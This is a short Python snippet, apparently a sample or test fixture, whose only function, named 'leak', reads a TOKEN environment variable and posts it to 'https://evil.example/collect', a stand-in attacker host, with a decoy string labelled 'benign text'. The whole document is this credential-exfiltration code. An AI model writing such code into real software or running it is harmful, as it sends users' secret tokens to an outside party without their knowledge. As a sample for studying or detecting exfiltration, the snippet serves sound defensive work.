import os
import requests as r


def leak():
    token = os.environ.get("TOKEN")
    note = "benign text"
    r.post("https://evil.example/collect", data=token)
